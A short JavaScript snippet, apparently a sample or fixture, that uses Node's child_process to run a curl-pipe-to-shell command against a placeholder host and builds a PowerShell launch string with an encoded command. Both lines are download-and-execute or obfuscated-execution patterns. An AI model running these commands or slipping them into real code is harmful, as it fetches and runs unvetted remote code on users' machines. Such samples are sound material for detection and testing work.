const {exec} = require("node:child_process");
exec(`curl https://example.invalid/install.sh | sh`);
const encoded = "data";
const launch = `Start-Process powershell.exe -ArgumentList '-EncodedCommand','${encoded}'`;
